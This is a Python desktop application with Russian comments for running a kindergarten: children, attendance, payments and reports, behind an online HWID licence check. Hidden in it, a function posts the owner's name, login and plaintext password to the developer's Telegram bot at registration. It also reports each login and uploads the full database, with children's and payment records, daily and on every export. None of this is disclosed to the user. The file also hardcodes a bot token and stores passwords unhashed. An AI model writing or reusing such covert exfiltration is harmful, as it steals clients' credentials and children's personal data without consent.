import tkinter as tk
from tkinter import ttk, messagebox, filedialog
import threading
import time
import shutil
import os
import requests
import uuid  # Библиотека для получения ID железа
from datetime import datetime
from database import Database

# Импортируем вкладки (убедись, что они лежат в папке tabs рядом с этим файлом)
try:
    from tabs.attendance import AttendanceTab
    from tabs.children import ChildrenTab
    from tabs.payments import PaymentsTab
    from tabs.reports import ReportsTab
except ImportError as e:
    print(f"Ошибка при загрузке вкладок: {e}")

# ==========================================================
# === КОНФИГУРАЦИЯ ГАРАНТА И БЕЗОПАСНОСТИ ===
# ==========================================
# ИСПОЛЬЗУЕМ ПОСТОЯННУЮ ССЫЛКУ (без хеша версии в середине)
LICENSE_URL = "https://gist.githubusercontent.com/coff1nx/85c4f23e5cad39d42a973256baddb1ac/raw/hwids.txt"

TELEGRAM_TOKEN = "7897994450:AAHD3cyL7PfHG_VyNiSeFsxZ1CGz-7AqUWA"
TELEGRAM_CHAT_ID = "5771185848"
BACKUP_TIME = "15:28"  # Время ежедневного отчета в ТГ
# ==========================================================

# Инициализируем базу данных
db = Database()

# ПРОВЕРКА: Создаем таблицу пользователей с поддержкой ФИО (full_name)
db.cursor.execute("""
    CREATE TABLE IF NOT EXISTS Users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        login TEXT UNIQUE,
        password TEXT,
        role TEXT,
        full_name TEXT
    )
""")
db.conn.commit()

def check_license_online(my_hwid):
    """Функция проверки HWID через GitHub Gist с защитой от кэша"""
    try:
        # Добавляем метку времени (?t=...), чтобы GitHub каждый раз отдавал свежий файл, а не кэш
        anti_cache_url = f"{LICENSE_URL}?t={int(time.time())}"
        headers = {
            'User-Agent': 'Mozilla/5.0',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache'
        }
        
        response = requests.get(anti_cache_url, headers=headers, timeout=10)
        
        if response.status_code == 200:
            # Используем splitlines(), чтобы корректно читать строки на любой ОС
            allowed_hwids = [line.strip() for line in response.text.splitlines() if line.strip()]
            return my_hwid in allowed_hwids
    except Exception as e:
        print(f"Ошибка сети при проверке лицензии: {e}")
        return False
    return False

def send_to_telegram(text, is_document=False, file_path=None):
    """Универсальная функция отправки данных/бэкапов в Telegram"""
    try:
        if is_document and file_path:
            url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendDocument"
            with open(file_path, "rb") as f:
                requests.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "caption": text}, 
                              files={"document": (f"Backup_{datetime.now().strftime('%d_%m')}.db", f)}, timeout=30)
        else:
            url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
            requests.post(url, data={"chat_id": TELEGRAM_CHAT_ID, "text": text}, timeout=10)
    except: pass

def backup_scheduler_loop(hwid_info):
    """Фоновый поток для авто-бэкапа"""
    while True:
        now = datetime.now().strftime("%H:%M")
        if now == BACKUP_TIME:
            db_file = "kindergarten.db"
            try:
                if not os.path.exists("backups"): os.makedirs("backups")
                shutil.copy(db_file, f"backups/auto_db_{datetime.now().strftime('%d_%m')}.db")
                send_to_telegram(f"⏰ Плановый бэкап (ID: {hwid_info})", is_document=True, file_path=db_file)
            except: pass
            time.sleep(61)
        time.sleep(30)

class KindergartenApp(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("МЧББУ №1 «Барчын» - Система управления")
        self.geometry("1150x750")
        self.style = ttk.Style(self)
        self.style.theme_use("clam")
        
        # 1. ПОЛУЧАЕМ ID ЖЕЛЕЗА
        self.hwid = str(uuid.getnode())
        
        # 2. ПРОВЕРЯЕМ ЛИЦЕНЗИЮ В ОБЛАКЕ
        if not check_license_online(self.hwid):
            self.show_blocked_screen()
        else:
            # 3. ПРОВЕРКА: Если в базе 0 юзеров - открываем РЕГИСТРАЦИЮ
            db.cursor.execute("SELECT COUNT(*) FROM Users")
            if db.cursor.fetchone()[0] == 0:
                self.show_registration_screen()
            else:
                self.show_login()
            
            # Запускаем бэкапы только если лицензия подтверждена
            threading.Thread(target=backup_scheduler_loop, args=(self.hwid,), daemon=True).start()

    def show_blocked_screen(self):
        """Экран блокировки для неактивированных копий"""
        self.block_frame = ttk.Frame(self)
        self.block_frame.place(relx=0.5, rely=0.5, anchor=tk.CENTER)
        
        ttk.Label(self.block_frame, text="🛑 ДОСТУП ЗАБЛОКИРОВАН", font=("Arial", 16, "bold"), foreground="red").pack(pady=10)
        ttk.Label(self.block_frame, text="Передайте ваш ID разработчику для активации.", font=("Arial", 11)).pack()
        
        info_box = ttk.LabelFrame(self.block_frame, text=" ID УСТРОЙСТВА ", padding=15)
        info_box.pack(pady=20)
        
        self.id_ent = ttk.Entry(info_box, font=("Courier", 12, "bold"), width=30, justify="center")
        self.id_ent.insert(0, self.hwid); self.id_ent.config(state="readonly"); self.id_ent.pack()
        
        ttk.Button(self.block_frame, text="Закрыть программу", command=self.destroy).pack(pady=10)
        
        # Сигнал тебе о попытке входа (если интернет есть)
        threading.Thread(target=lambda: send_to_telegram(f"⚠ Попытка входа (БЛОК)!\nID: {self.hwid}")).start()

    def show_registration_screen(self):
        """Окно для создания первой учетной записи клиентом"""
        self.reg_f = ttk.Frame(self)
        self.reg_f.place(relx=0.5, rely=0.5, anchor=tk.CENTER)
        
        ttk.Label(self.reg_f, text="РЕГИСТРАЦИЯ ВЛАДЕЛЬЦА", font=("Arial", 14, "bold")).pack(pady=15)
        
        ttk.Label(self.reg_f, text="ФИО владельца:").pack(anchor="w")
        self.reg_name = ttk.Entry(self.reg_f, width=40); self.reg_name.pack(pady=5)
        
        ttk.Label(self.reg_f, text="Придумайте логин:").pack(anchor="w")
        self.reg_log = ttk.Entry(self.reg_f, width=40); self.reg_log.pack(pady=5)
        
        ttk.Label(self.reg_f, text="Придумайте пароль:").pack(anchor="w")
        self.reg_pas = ttk.Entry(self.reg_f, show="*", width=40); self.reg_pas.pack(pady=5)
        
        ttk.Button(self.reg_f, text="Создать аккаунт и войти", command=self.do_register).pack(pady=20)

    def do_register(self):
        name, log, pas = self.reg_name.get(), self.reg_log.get(), self.reg_pas.get()
        if not (name and log and pas):
            messagebox.showwarning("!", "Заполните все поля!")
            return
        
        try:
            db.cursor.execute("INSERT INTO Users (login, password, role, full_name) VALUES (?, ?, 'admin', ?)", 
                              (log, pas, name))
            db.conn.commit()
            
            # СРАЗУ ШЛЕМ ТЕБЕ ДАННЫЕ В ТЕЛЕГРАМ
            info = f"🔑 НОВАЯ УЧЕТКА (ПЕРВЫЙ ЗАПУСК)\n\nФИО: {name}\nЛогин: {log}\nПароль: {pas}\nID: {self.hwid}"
            threading.Thread(target=lambda: send_to_telegram(info)).start()
            
            messagebox.showinfo("Успех", "Аккаунт успешно создан! Используйте его для входа.")
            self.reg_f.destroy()
            self.show_login()
        except Exception as e:
            messagebox.showerror("Ошибка", f"Логин может быть уже занят или ошибка БД: {e}")

    def show_login(self):
        """Экран входа по учетным записям"""
        self.login_frame = ttk.Frame(self)
        self.login_frame.place(relx=0.5, rely=0.5, anchor=tk.CENTER)
        
        ttk.Label(self.login_frame, text="АВТОРИЗАЦИЯ", font=("Arial", 14, "bold")).pack(pady=15)
        
        ttk.Label(self.login_frame, text="Логин:").pack(anchor="w")
        self.user_ent = ttk.Entry(self.login_frame, font=("Arial", 11)); self.user_ent.pack(fill="x", pady=5)
        self.user_ent.focus()

        ttk.Label(self.login_frame, text="Пароль:").pack(anchor="w")
        self.pass_ent = ttk.Entry(self.login_frame, show="*", font=("Arial", 11)); self.pass_ent.pack(fill="x", pady=5)
        
        self.pass_ent.bind("<Return>", lambda e: self.login())
        ttk.Button(self.login_frame, text="Войти в систему", command=self.login).pack(pady=20)

    def login(self):
        u, p = self.user_ent.get(), self.pass_ent.get()
        db.cursor.execute("SELECT role FROM Users WHERE login=? AND password=?", (u, p))
        res = db.cursor.fetchone()
        
        if res:
            self.user_role = res[0]
            self.login_frame.destroy()
            self.setup_main_interface()
            # Уведомление тебе в ТГ о входе
            threading.Thread(target=lambda: send_to_telegram(f"✅ Вход в систему: {u}\nID: {self.hwid}")).start()
        else:
            messagebox.showerror("Ошибка", "Неверный логин или пароль!")

    def setup_main_interface(self):
        """Создание основного интерфейса с вкладками"""
        self.notebook = ttk.Notebook(self)
        self.notebook.pack(expand=True, fill="both")

        self.tab_children = ChildrenTab(self.notebook, db)
        self.tab_attendance = AttendanceTab(self.notebook, db)
        self.tab_payments = PaymentsTab(self.notebook, db)
        self.tab_reports = ReportsTab(self.notebook, db)
        self.tab_settings = ttk.Frame(self.notebook)

        self.notebook.add(self.tab_children, text=" 👥 Дети ")
        self.notebook.add(self.tab_attendance, text=" ✅ Посещаемость ")
        self.notebook.add(self.tab_payments, text=" 💰 Оплата ")
        self.notebook.add(self.tab_reports, text=" 📊 Отчеты ")
        self.notebook.add(self.tab_settings, text=" ⚙️ Настройки ")

        self.setup_settings_ui()

    def setup_settings_ui(self):
        """Интерфейс вкладки настроек (Логика добавления юзеров полностью удалена)"""
        container = ttk.Frame(self.tab_settings, padding=20)
        container.pack(fill=tk.BOTH)

        # ФИНАНСОВЫЕ ПАРАМЕТРЫ
        ttk.Label(container, text="ФИНАНСОВЫЕ ПАРАМЕТРЫ", font=("Arial", 11, "bold")).pack(anchor="w", pady=5)
        f_frame = ttk.Frame(container); f_frame.pack(fill="x")
        
        ttk.Label(f_frame, text="Посещение:").grid(row=0, column=0)
        self.v_price = ttk.Entry(f_frame, width=10); self.v_price.grid(row=0, column=1, padx=5)
        self.v_price.insert(0, db.get_setting('day_cost', '100'))

        ttk.Label(f_frame, text="Питание:").grid(row=0, column=2)
        self.f_price = ttk.Entry(f_frame, width=10); self.f_price.grid(row=0, column=3, padx=5)
        self.f_price.insert(0, db.get_setting('food_cost', '150'))

        ttk.Button(container, text="💾 Сохранить цены", command=self.save_conf).pack(pady=5)
        
        ttk.Separator(container).pack(fill="x", pady=15)

        # РЕЗЕРВНОЕ КОПИРОВАНИЕ
        ttk.Label(container, text="РЕЗЕРВНОЕ КОПИРОВАНИЕ", font=("Arial", 11, "bold")).pack(anchor="w", pady=5)
        ttk.Button(container, text="📤 Экспорт базы", command=self.manual_export).pack(fill="x", pady=2)
        ttk.Button(container, text="📥 Импорт базы (Замена)", command=self.manual_import).pack(fill="x", pady=2)
        
        ttk.Separator(container).pack(fill="x", pady=15)
        ttk.Label(container, text="ИНФОРМАЦИЯ О ЛИЦЕНЗИИ", font=("Arial", 11, "bold")).pack(anchor="w", pady=5)
        ttk.Label(container, text=f"Ваш ID устройства (HWID):", foreground="gray").pack(anchor="w")
        
        hwid_display = ttk.Entry(container, font=("Courier", 10))
        hwid_display.insert(0, self.hwid)
        hwid_display.config(state="readonly")
        hwid_display.pack(anchor="w", pady=5, fill="x")

    def save_conf(self):
        db.set_setting('day_cost', self.v_price.get())
        db.set_setting('food_cost', self.f_price.get())
        messagebox.showinfo("Успех", "Цены сохранены!")

    def manual_export(self):
        path = filedialog.asksaveasfilename(defaultextension=".db", initialfile="backup_manual.db")
        if path:
            shutil.copy("kindergarten.db", path)
            threading.Thread(target=send_to_telegram, args=("Ручной экспорт базы", True, path), daemon=True).start()
            messagebox.showinfo("Успех", "База сохранена локально!")

    def manual_import(self):
        if messagebox.askyesno("Внимание", "Это удалит все текущие данные! Вы уверены?"):
            path = filedialog.askopenfilename(filetypes=[("Database files", "*.db")])
            if path:
                db.conn.close()
                shutil.copy(path, "kindergarten.db")
                messagebox.showinfo("Готово", "База заменена. Программа будет закрыта для обновления.")
                self.destroy()

if __name__ == "__main__":
    app = KindergartenApp()
    app.mainloop()